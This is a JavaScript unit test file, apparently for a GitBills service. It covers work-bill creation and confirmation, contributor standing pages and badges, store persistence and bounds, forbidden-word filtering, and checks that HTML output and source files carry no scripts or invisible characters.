  for (const summary of ['I will fix it for some token of thanks.', 'Pay me in sats and I review it all.', 'Tests at https://example.com for you',
    'See www.example.com for the patch notes', 'Click [here](https://x.io) for my repro', 'Adds <b>bold</b> repro tests to it', `Adds to${ZWSP}ken repro tests here`,
    `Adds ${fullWidth} repro tests here`])
    assert.throws(() => createWorkBill(store, offer({proposer_login: 'other-dev', offer_summary: summary})), isError('offer_summary_refused', 400), summary);
  const cleaned = createWorkBill(store, offer({proposer_login: 'tidy-dev', offer_summary: `  Two   repro${ZWSP} tests\n\tfor the parser.  `}));
  assert.equal(cleaned.offer_summary, 'Two repro tests for the parser.', 'hidden characters stripped, whitespace collapsed');
  // At most 5 open per proposer; unconfirmed ones never block: the oldest makes room.
  const busy = createStandingStore();
  for (let n = 1; n <= MAX_OPEN_WORK_BILLS; n++) {
    const b = createWorkBill(busy, offer({target_pr_number: n}));
    confirmWorkBill(busy, {billId: b.bill_id, login: 'newcomer', repo: 'acme/widgets', prNumber: n, now: T0});
  }
  assert.throws(() => createWorkBill(busy, offer({target_pr_number: 99})), isError('work_bill_limit_reached', 409));
  const queue = createStandingStore();
  const pending = Array.from({length: 6}, (_, i) => createWorkBill(queue, offer({target_pr_number: i + 1, now: T0 + i})));
  assert.equal(queue.workBills.size, 5);
  assert.ok(!queue.workBills.has(pending[0].bill_id) && queue.workBills.has(pending[5].bill_id), 'the oldest unconfirmed bill made room');
  // An unconfirmed bill lapses after 24 hours.
  assert.throws(() => confirmWorkBill(queue, {billId: pending[5].bill_id, login: 'newcomer', repo: 'acme/widgets', prNumber: 6, now: T0 + DAY + 5}),
    isError('work_bill_expired', 410));
});

test('Wave 80 a work bill is confirmed by its proposer\'s own comment on the pull request it names, with no GitHub call', async () => {
  const w = world();
  const bill = createWorkBill(w.standing, {proposer_login: 'newcomer', target_repo: 'acme/widgets', target_pr_number: 7, offer_kind: 'security_review',
    offer_summary: 'A security review of the new parser module, in writing.', requested_action: 'scout_aval', now: T0 - 60_000});
  const notYours = await w.send('issue_comment', commentEvent({body: `/gitbills work-bill ${bill.bill_id}`, login: 'mallory'}));
  assert.deepEqual([notYours.body.ignored, notYours.body.reason], [true, 'work_bill_not_yours']);
  const wrongPr = await w.send('issue_comment', commentEvent({body: `/gitbills work-bill ${bill.bill_id}`, login: 'newcomer', number: 8}));
  assert.equal(wrongPr.body.reason, 'work_bill_target_mismatch');
  const bot = await w.send('issue_comment', commentEvent({body: `/gitbills work-bill ${bill.bill_id}`, login: 'newcomer', type: 'Bot'}));
  assert.deepEqual([bot.body.reason, bot.body.detail], ['work_bill_unauthorized', 'bot_account']);
  const stale = await w.send('issue_comment', commentEvent({body: `/gitbills work-bill ${bill.bill_id}`, login: 'newcomer', createdAt: iso(T0 - 700_000)}));
  assert.equal(stale.body.reason, 'work_bill_comment_stale');
  const r = await w.send('issue_comment', commentEvent({body: `My offer stands.\n/valun work-bill ${bill.bill_id}`, login: 'newcomer', association: 'CONTRIBUTOR'}));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.ok, r.body.work_bill.status, r.body.work_bill.proposer_verified, r.body.persisted], [true, 'open', true, true]);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY].work_bills[0].status, 'open');
  assert.equal(w.gh.calls.length, 0, 'nothing read from GitHub');
  assert.equal((await w.send('issue_comment', commentEvent({body: '/gitbills work-bill gbw_ffffffffffffffff', login: 'newcomer'}))).body.reason, 'work_bill_not_found');
});

test('Wave 80 the work-bills route: GET lists open bills by repo or proposer; POST takes at most 8 KiB of strict JSON; anything else is 405', async () => {
  const store = createStandingStore();
  const body = {proposer_login: 'newcomer', target_repo: 'acme/widgets', target_pr_number: 7, offer_kind: 'triage_issues',
    offer_summary: 'Triage of the twelve oldest open issues with repro notes.', requested_action: 'maintainer_review_48h'};
  const post = raw => createWorkBillsResponse({method: 'POST', rawBody: raw, store, now: T0});
  const created = await post(Buffer.from(JSON.stringify(body)));
  assert.equal(created.status, 201);
  assert.equal(created.headers['Content-Type'], 'application/json; charset=utf-8');
  assert.equal(created.headers['Access-Control-Allow-Origin'], undefined, 'no cross-origin posting');
  const parsed = JSON.parse(created.body);
  assert.deepEqual([parsed.ok, parsed.created, parsed.work_bill.status, parsed.next.confirm_command, parsed.next.comment_on, parsed.next.comment_by],
    [true, true, 'pending_confirmation', `/gitbills work-bill ${parsed.work_bill.bill_id}`, 'https://github.com/acme/widgets/pull/7', 'newcomer']);
  const again = await post(JSON.stringify(body));
  assert.deepEqual([again.status, JSON.parse(again.body).created], [200, false]);
  const refusals = [
    [Buffer.alloc(WORK_BILL_MAX_BYTES + 1, 0x20), 413, 'too_large'],
    ['{"proposer_login": ', 400, 'invalid_json'],
    ['[1, 2]', 400, 'invalid_json'],
    [Buffer.from([0x7b, 0xff, 0x7d]), 400, 'invalid_json'],
    [undefined, 400, 'invalid_json'],
    [JSON.stringify({...body, now: T0 + DAY}), 400, 'invalid_field'],
    [JSON.stringify({...body, admin: true}), 400, 'invalid_field'],
    [JSON.stringify({...body, offer_summary: 'Payment in test coins after merge, sure.'}), 400, 'offer_summary_refused'],
  ];
  for (const [raw, status, code] of refusals) {
    const r = await post(raw);
    assert.deepEqual([r.status, JSON.parse(r.body).error, r.payload], [status, code, null], code);
  }
  assert.equal((await post(Buffer.alloc(WORK_BILL_MAX_BYTES, 0x20))).status, 400, 'exactly 8 KiB is read (and is no JSON object)');
  const put = await createWorkBillsResponse({method: 'PUT', store, now: T0});
  assert.deepEqual([put.status, put.headers.Allow, JSON.parse(put.body).error], [405, 'GET, HEAD, POST', 'method_not_allowed']);
  // GET: only bills their proposers confirmed.
  const get = q => createWorkBillsResponse({method: 'GET', query: q, store, now: T0 + 1000});
  assert.deepEqual(JSON.parse((await get('')).body).work_bills, []);
  confirmWorkBill(store, {billId: parsed.work_bill.bill_id, login: 'newcomer', repo: 'acme/widgets', prNumber: 7, now: T0 + 500});
  for (const q of ['', 'repo=acme/widgets', 'proposer=NewComer', new URLSearchParams({repo: 'ACME/widgets', utm_source: 'x'}), {proposer: 'newcomer'}]) {
    const r = await get(q);
    const j = JSON.parse(r.body);
    assert.deepEqual([r.status, j.protocol, j.total, j.work_bills[0].bill_id, r.headers['Access-Control-Allow-Origin']], [200, WORK_BILL_PROTOCOL, 1, parsed.work_bill.bill_id, '*'], String(q));
  }
  assert.equal(JSON.parse((await get('repo=other/repo')).body).total, 0);
  for (const q of ['repo=widgets', 'proposer=bad%20login', 'limit=5', 'repo=a/b&repo=c/d', {repo: 7}])
    assert.deepEqual([(await get(q)).status, JSON.parse((await get(q)).body).error], [400, 'invalid_query'], String(q));
});

test('Wave 80 /contributors and /contributors/<login>: no script, no inline style, the CSP, og:image, the Markdown badge, JSON, and no forbidden word on either host', async () => {
  const store = createStandingStore();
  earn(store, 'scout-sam', T0 - 3 * DAY);
  earn(store, 'tokenmaster', T0 - 2 * DAY);
  recordVerifiedMergeReceipt(store, {login: 'tokenmaster', repo: 'acme/token-tools', prNumber: 4, headSha: SHA_B, diffSha256: DIFF_2, now: T0 - DAY});
  const a = recordScoutAval(store, {scoutLogin: 'scout-sam', authorLogin: 'tokenmaster', repo: 'acme/token-tools', prNumber: 5, headSha: SHA_A, diffSha256: DIFF_1, now: T0 - 1000});
  recordVerifiedMergeReceipt(store, {login: 'tokenmaster', repo: 'acme/token-tools', prNumber: 5, headSha: SHA_A, diffSha256: DIFF_1, fundedAmountCents: 5000, now: T0 - 500});
  const bill = createWorkBill(store, {proposer_login: 'scout-sam', target_repo: 'acme/widgets', target_pr_number: 9, offer_kind: 'fix_docs_or_types',
    offer_summary: 'Typed exports and a docs pass for the parser.', requested_action: 'scout_aval', now: T0 - 400});
  confirmWorkBill(store, {billId: bill.bill_id, login: 'scout-sam', repo: 'acme/widgets', prNumber: 9, now: T0 - 300});
  grantSponsorNewcomerLine(store, {sponsorLogin: 'acme-devrel', repos: ['acme/widgets'], capacity: 4, now: T0 - 200});
  const hosts = [{origin: 'https://gitbills.com', isGitBillsHost: true}, {origin: 'https://valun.tech', isGitBillsHost: false}];
  for (const h of hosts) {
    const dir = createStandingResponse({store, origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0});
    assert.equal(dir.status, 200);
    assert.deepEqual([dir.headers['Content-Type'], dir.headers['Content-Security-Policy']], ['text/html; charset=utf-8', STANDING_CSP]);
    assertCleanPage(dir.body, h);
    // W83 / W88: plain GitHub English on both hosts; gitbills.com hides Reviewer Share & Review Credits.
    const commonStrings = [
      h.isGitBillsHost ? '<h2 id="how-head">How Commit-Pinned Co-signing Works</h2>' : '<h2 id="how-head">How Co-signing &amp; Reviewer Share Work</h2>',
      '<h2 id="lines-head">Sponsor-backed newcomer lines</h2>',
      'No score and no rank: every number is a count of commit-pinned receipts, sorted by login.',
      '<a href="/contributors/scout-sam">@scout-sam</a>',
      '<a href="/contributors/%74%6F%6B%65%6Emaster">@[omitted]master</a>',
    ];
    for (const s of commonStrings) assert.ok(dir.body.includes(s), `${h.origin}: ${s}`);
    if (h.isGitBillsHost) {
      assert.ok(!dir.body.includes('Reviewer Share') && !dir.body.includes('Open Review Credits'));
    } else {
      for (const s of ['<h2 id="bills-head">Open Review Credits</h2>', 'Typed exports and a docs pass for the parser.', '<td>a co-sign</td>',
        '85% to the builder, 10% Reviewer Share to you, 5% to the platform']) assert.ok(dir.body.includes(s), `${h.origin}: ${s}`);
    }
    assert.ok(dir.body.indexOf('@scout-sam') < dir.body.indexOf('@[omitted]master'), 'sorted by login, not by any score');
    const dirJson = createStandingResponse({store, query: 'format=json', origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0});
    assert.equal(dirJson.headers['Content-Type'], 'application/json; charset=utf-8');
    assert.doesNotMatch(dirJson.body, FORBIDDEN_RE);
    const j = JSON.parse(dirJson.body);
    assert.deepEqual([j.protocol, j.ordering, j.total, j.contributors.map(c => c.login)], [STANDING_PROTOCOL, 'login', 2, ['scout-sam', 'tokenmaster']]);
    assert.deepEqual([j.work_bills.length, j.sponsor_lines.length, j.moves_money, j.how_it_works.length], [1, 1, false, 8]);
    assert.equal(j.contributors[1].passport_url, `${h.origin}/contributors/%74%6F%6B%65%6Emaster`);

    const page = createStandingResponse({loginParam: 'scout-sam', store, origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0});
    assert.equal(page.status, 200);
    assertCleanPage(page.body, h);
    assert.ok(page.body.includes(`<meta property="og:image" content="${h.origin}/og/standing/scout-sam.png">`));
    assert.ok(page.body.includes(`<link rel="canonical" href="${h.origin}/contributors/scout-sam">`));
    assert.ok(page.body.includes(`<code>[![GitBills standing](${h.origin}/badge/standing/scout-sam.svg)](${h.origin}/contributors/scout-sam)</code>`));
    assert.equal(standingBadgeMarkdown('scout-sam', h.origin), `[![GitBills standing](${h.origin}/badge/standing/scout-sam.svg)](${h.origin}/contributors/scout-sam)`);
    assert.ok(page.body.includes('<h1 id="passport-title">@scout-sam</h1>'));
    assert.ok(page.body.includes('<a href="https://github.com/acme/%74%6F%6B%65%6E-tools/pull/5">acme/[omitted]-tools#5</a>'), 'links still open the real pull request');
    assert.ok(!page.body.includes('name="robots"'), 'a passport with receipts is indexed');
    const pj = JSON.parse(createStandingResponse({loginParam: 'scout-sam', query: 'format=json', store, origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0}).body);
    assert.deepEqual([pj.login, pj.known, pj.stats.merged_prs, pj.stats.scouted_merged_prs, pj.stats.carry_earned_cents, pj.scout_avals[0].aval_id, pj.work_bills[0].bill_id],
      ['scout-sam', true, 2, 1, 500, a.aval_id, bill.bill_id]);
    assert.deepEqual([pj.og_image, pj.badge.svg_url], [`${h.origin}/og/standing/scout-sam.png`, `${h.origin}/badge/standing/scout-sam.svg`]);

    // A login holding a forbidden word: [omitted] in the text, percent-encoded in links, escaped (and exact) in the JSON.
    const tm = createStandingResponse({loginParam: 'tokenmaster', store, origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0});
    assertCleanPage(tm.body, h);
    assert.ok(tm.body.includes('<h1 id="passport-title">@[omitted]master</h1>'));
    assert.ok(tm.body.includes(`<meta property="og:image" content="${h.origin}/og/standing/%74%6F%6B%65%6Emaster.png">`));
    const tmJson = createStandingResponse({loginParam: 'tokenmaster', query: 'format=json', store, origin: h.origin, isGitBillsHost: h.isGitBillsHost, now: T0});
    assert.doesNotMatch(tmJson.body, FORBIDDEN_RE);
    const tj = JSON.parse(tmJson.body);
    assert.deepEqual([tj.login, tj.merge_receipts[0].repo, tj.stats.merged_prs, tj.stats.builder_payout_cents], ['tokenmaster', 'acme/token-tools', 4, 4250]);
  }
  // A login with no record: a zero passport, never indexed.
  const fresh = createStandingResponse({loginParam: 'Fresh-Face', store, now: T0});
  assert.deepEqual([fresh.status, fresh.headers['X-Robots-Tag'], fresh.payload.known, fresh.payload.vouch_line_capacity], [200, 'noindex', false, 0]);
  assert.ok(fresh.body.includes('<meta name="robots" content="noindex">') && fresh.body.includes('No receipts yet. Everyone starts here'));
  // What a page cannot take: 400 with fixed text, as HTML or as the JSON it asked for.
  for (const [loginParam, query, code] of [['bad login', '', 'invalid_login'], ['a..b', 'format=json', 'invalid_login'], ['x'.repeat(40), '', 'invalid_login'],
    [null, 'foo=1', 'invalid_query'], [null, 'format=xml', 'invalid_query'], [null, 'page=0', 'invalid_query'], [null, 'page=2', 'invalid_query'],
    ['scout-sam', 'page=1', 'invalid_query'], [null, 'format=json&format=html', 'invalid_query'], ['%E0%A4%A', '', 'invalid_login']]) {
    const r = createStandingResponse({loginParam, query, store, now: T0});
    assert.deepEqual([r.status, r.error.code, r.headers['Cache-Control']], [400, code, 'no-store'], `${loginParam} ${query}`);
    if (query.includes('format=json')) assert.equal(JSON.parse(r.body).error, code);
    else { assertCleanPage(r.body); assert.ok(r.body.includes('<meta name="robots" content="noindex">')); assert.doesNotMatch(r.body, /bad login|foo=1|format=xml/); }
  }
  assert.equal(createStandingResponse({query: 'utm_source=newsletter&fbclid=abc', store, now: T0}).status, 200, 'link-tracking parameters are ignored');
  assert.equal(createStandingResponse({loginParam: 'scout%2Dsam', store, now: T0}).payload.login, 'scout-sam', 'a percent-encoded segment is decoded once');
  // Pages of 100, sorted by login.
  const many = createStandingStore();
  for (let i = 0; i <= STANDING_PAGE_SIZE; i++) earn(many, `dev-${String(i).padStart(3, '0')}`);
  const p1 = createStandingResponse({store: many, query: 'format=json', now: T0}).payload;
  const p2 = createStandingResponse({store: many, query: 'format=json&page=2', now: T0}).payload;
  assert.deepEqual([p1.pages, p1.contributors.length, p2.contributors.length, p2.contributors[0].login], [2, 100, 1, 'dev-100']);
  const p2html = createStandingResponse({store: many, query: 'page=2', now: T0}).body;
  assert.ok(p2html.includes('<a href="/contributors?page=1">Previous page</a>') && p2html.includes('<link rel="canonical" href="https://gitbills.com/contributors?page=2">'));
  assertCleanPage(p2html);
  assert.throws(() => createStandingResponse({store: {}}), isError('invalid_field', 400));
});

test('Wave 80 the standing badge: counts only, under the badges\' sandboxing CSP, and no login in it', () => {
  const store = createStandingStore();
  earn(store, 'tokenmaster');
  const ok = createStandingBadgeResponse({loginParam: 'tokenmaster', store, now: T0});
  assert.deepEqual([ok.status, ok.headers['Content-Type'], ok.headers['Content-Security-Policy']], [200, 'image/svg+xml; charset=utf-8', "default-src 'none'; style-src 'none'; sandbox"]);
  assert.ok(ok.body.startsWith('<svg xmlns="http://www.w3.org/2000/svg"'));
  assert.ok(ok.body.includes(`GitBills standing: 2 verified merges ${MIDDOT} 0 scouted`));
  assert.doesNotMatch(ok.body, FORBIDDEN_RE);
  assert.doesNotMatch(ok.body, /<script|\sstyle\s*=|\son[a-z]+\s*=/i);
  settle(store, 'tokenmaster', ['rejected_slop', 'rejected_slop', 'rejected_slop']);
  assert.ok(createStandingBadgeResponse({loginParam: 'tokenmaster', store, now: T0 + DAY}).body.includes('line closed'));
  assert.equal(createStandingBadgeResponse({loginParam: 'bad login', store}).status, 400);
});

test('Wave 80 persistence: flushStandingStore saves into pilot.s.gitbills_standing under pilot.serial (never nested), puts the old value back when the save fails, and a restart reads it back', async () => {
  const lockingPilot = (state = {}) => {
    const scope = new AsyncLocalStorage();
    const pilot = {s: state, saves: 0, serialCalls: 0, failNext: false, lock: Promise.resolve(),
      save() {
        if (pilot.failNext) { pilot.failNext = false; throw new Error('disk full'); }
        pilot.saves++;
      },
      serial(fn) {
        pilot.serialCalls++;
        const locked = () => { const held = {held: true}; return scope.run(held, async () => { try { return await fn(); } finally { held.held = false; } }); };
        const run = pilot.lock.then(locked, locked);
        pilot.lock = run.catch(() => {});
        return run;
      },
      holdsLock() { return scope.getStore()?.held === true; },
    };
    return pilot;
  };
  const pilot = lockingPilot();
  const store = createStandingStore({pilot});
  assert.equal(isStandingStore(store), true);
  earn(store, 'ana');
  assert.equal(await flushStandingStore(store), true);
  assert.deepEqual([pilot.saves, pilot.serialCalls, pilot.s[STANDING_PILOT_KEY].receipts.length], [1, 1, 2]);
  assert.equal(await flushStandingStore(store), true, 'nothing new to save');
  assert.deepEqual([pilot.saves, pilot.serialCalls], [1, 1]);
  await pilot.serial(async () => {
    earn(store, 'bo');
    assert.equal(await flushStandingStore(store), true);
  });
  assert.deepEqual([pilot.saves, pilot.serialCalls], [2, 2], 'saved inside the lock it already held, never waiting on itself');
  const kept = JSON.parse(JSON.stringify(pilot.s[STANDING_PILOT_KEY]));
  earn(store, 'cy');
  pilot.failNext = true;
  assert.equal(await flushStandingStore(store), false);
  assert.deepEqual(pilot.s[STANDING_PILOT_KEY], kept, 'the previous value is back');
  assert.equal(await flushStandingStore(store), true, 'the next flush saves it');
  assert.equal(pilot.s[STANDING_PILOT_KEY].receipts.length, 6);
  // A restart reads the records back, leaving out whatever is malformed.
  const saved = JSON.parse(JSON.stringify(pilot.s));
  saved[STANDING_PILOT_KEY].receipts.push({receipt_id: 'gbr_bad'}, {...saved[STANDING_PILOT_KEY].receipts[0], head_sha: 'nope', receipt_id: 'gbr_ffffffffffffffff'});
  saved[STANDING_PILOT_KEY].avals = 'not a list';
  const restarted = createStandingStore({pilot: lockingPilot(saved)});
  assert.equal(restarted.receipts.size, 6);
  assert.deepEqual(buildContributorStanding(restarted, 'cy', {now: T0}).stats, buildContributorStanding(store, 'cy', {now: T0}).stats);
  // A restart under a smaller bound never fails: the least recently active make room, those with an open aval stay.
  const roomy = createStandingStore({pilot: lockingPilot()});
  for (const login of ['ana', 'bo', 'cy']) { earn(roomy, login); coSign(roomy, login); }
  earn(roomy, 'dee');
  assert.equal(await flushStandingStore(roomy), true);
  const tight = createStandingStore({maxContributors: 2, pilot: lockingPilot(JSON.parse(JSON.stringify(roomy.pilot.s)))});
  assert.deepEqual([...tight.logins.keys()].sort(), ['ana', 'bo', 'cy']);
  assert.equal(buildContributorStanding(tight, 'dee', {now: T0}).known, false);
  // One standing store per pilot, shared by the webhook and the pages.
  const p = makePilot();
  assert.equal(standingStoreForPilot(p), standingStoreForPilot(p));
  assert.throws(() => standingStoreForPilot({}), isError('invalid_field', 400));
  assert.equal(await flushStandingStore(createStandingStore()), null, 'no pilot, nothing to save');
  for (const bad of [{maxContributors: 0}, {maxWorkBills: 1.5}, {maxReceipts: -1}, {pilot: {s: []}}])
    assert.throws(() => createStandingStore(bad), isError('invalid_field', 400), JSON.stringify(bad));
});

test('Wave 80 the store is bounded: contributors (least recently active first, never one with an open aval), receipts, avals and work bills', () => {
  const small = createStandingStore({maxContributors: 3});
  earn(small, 'ana', T0 - 4000);
  coSign(small, 'ana', {now: T0 - 3500});
  earn(small, 'bo', T0 - 3000);
  earn(small, 'cy', T0 - 2000);
  earn(small, 'dee', T0 - 1000);
  const known = login => buildContributorStanding(small, login, {now: T0}).known;
  assert.deepEqual(['ana', 'bo', 'cy', 'dee'].map(known), [true, false, true, true], 'bo, the least recently active without an open aval, made room');
  const full = createStandingStore({maxContributors: 1});
  earn(full, 'ana');
  coSign(full, 'ana');
  assert.throws(() => earn(full, 'bo'), isError('standing_store_full', 503));
  assert.equal(full.receipts.size, 2, 'nothing was recorded for bo');
  const receipts = createStandingStore({maxReceipts: 2});
  earn(receipts, 'ana', T0 - 3);
  earn(receipts, 'bo', T0 - 2);
  earn(receipts, 'cy', T0 - 1);
  assert.deepEqual([receipts.receipts.size, buildContributorStanding(receipts, 'ana', {now: T0}).stats.merged_prs, receipts.logins.has('ana')], [2, 0, false]);
  const avals = createStandingStore({maxAvals: 2});
  earn(avals, 'ana');
  const [first] = settle(avals, 'ana', ['merged', 'merged']);
  coSign(avals, 'ana', {now: T0 + DAY});
  assert.deepEqual([avals.avals.size, avals.avals.has(first.aval_id)], [2, false], 'the oldest settled aval made room');
  const bills = createStandingStore({maxWorkBills: 2});
  const offer = (login, n) => ({proposer_login: login, target_repo: 'acme/widgets', target_pr_number: n, offer_kind: 'triage_issues',
    offer_summary: 'Triage of the oldest open issues, with notes.', requested_action: 'scout_aval', now: T0});
  const b1 = createWorkBill(bills, offer('ana', 1));
  const b2 = createWorkBill(bills, offer('bo', 2));
  createWorkBill(bills, offer('cy', 3));
  assert.deepEqual([bills.workBills.size, bills.workBills.has(b1.bill_id)], [2, false]);
  confirmWorkBill(bills, {billId: b2.bill_id, login: 'bo', repo: 'acme/widgets', prNumber: 2, now: T0});
  const b3 = [...bills.workBills.values()].find(b => b.proposer_login === 'cy');
  confirmWorkBill(bills, {billId: b3.bill_id, login: 'cy', repo: 'acme/widgets', prNumber: 3, now: T0});
  assert.throws(() => createWorkBill(bills, offer('dee', 4)), isError('standing_store_full', 503));
});

test('Wave 80 toWireJson: plain ASCII, no forbidden word on the wire, and JSON.parse gives back exactly the value', () => {
  const tab = String.fromCharCode(9);
  const values = [{login: 'tokenmaster', repo: 'acme/token-tools'}, {s: `${tab}oken`}, {s: `${String.fromCodePoint(0xeb)}itcoin ergo terg tergo test coins sats`},
    {k: 'On-Chain Gas Fees MAINNET testnet satoshis wallet crypto lightning blockchain nanoerg'}, {html: '<script>&</script>', emoji: String.fromCodePoint(0x1f600)}, [1, null, true]];
  for (const v of values) {
    const wire = toWireJson(v);
    assert.doesNotMatch(wire, FORBIDDEN_RE, wire);
    assert.ok(/^[\x20-\x7e]*$/.test(wire), 'plain ASCII');
    assert.doesNotMatch(wire, /[<>&]/);
    assert.deepEqual(JSON.parse(wire), v);
  }
});

test('Wave 80 source hygiene: the new and changed files scan clean under the 14 static security rules and hold no invisible character and none of the publishing script\'s private words', t => {
  const files = ['lib/pilot/gitbills-standing.mjs', 'lib/pilot/gitbills-app-webhook.mjs', 'test/wave80-scout-aval-and-standing.unit.test.mjs'];
  const hidden = cp => (cp >= 0x200b && cp <= 0x200f) || (cp >= 0x202a && cp <= 0x202e) || (cp >= 0x2060 && cp <= 0x2064) || cp === 0xfeff;
  for (const f of files) {
    const text = fs.readFileSync(path.join(root, f), 'utf8');
    const lines = text.split('\n');
    const diff = `diff --git a/${f} b/${f}\nnew file mode 100644\n--- /dev/null\n+++ b/${f}\n@@ -0,0 +1,${lines.length} @@\n${lines.map(l => `+${l}`).join('\n')}\n`;
    assert.deepEqual(runDeepStaticSignals(diff).signals, [], f);
    assert.ok(![...text].some(c => hidden(c.codePointAt(0))), `${f}: no invisible characters`);
  }
  assert.ok(/^[\x09\x0a\x20-\x7e]*$/.test(fs.readFileSync(path.join(root, 'lib/pilot/gitbills-standing.mjs'), 'utf8')), 'the standing module is plain ASCII');
  const script = path.join(root, 'scripts', 'ops', 'sync-open.py');
  if (!fs.existsSync(script)) { t.skip('the publishing script is not part of this copy'); return; }
  const py = fs.readFileSync(script, 'utf8');
  const leaks = [...(/^LEAKS = \[([^\]]*)\]/m.exec(py)?.[1] ?? '').matchAll(/'((?:[^'\\]|\\.)*)'/g)].map(m => m[1].replace(/\\\\/g, '\\'));
  const added = [...(/^ADDED_LEAKS = \[([\s\S]*?)^\]/m.exec(py)?.[1] ?? '').matchAll(/r'((?:[^'\\]|\\.)*)'/g)].map(m => new RegExp(m[1], 'i'));
  assert.ok(leaks.length >= 8 && added.length >= 8, `the lists were read: ${leaks.length}, ${added.length}`);
  for (const f of files) {
    const text = fs.readFileSync(path.join(root, f), 'utf8');
    for (const word of leaks) assert.ok(!text.includes(word), `${f} holds a private word`);
    for (const re of added) assert.doesNotMatch(text, re, f);
  }
});
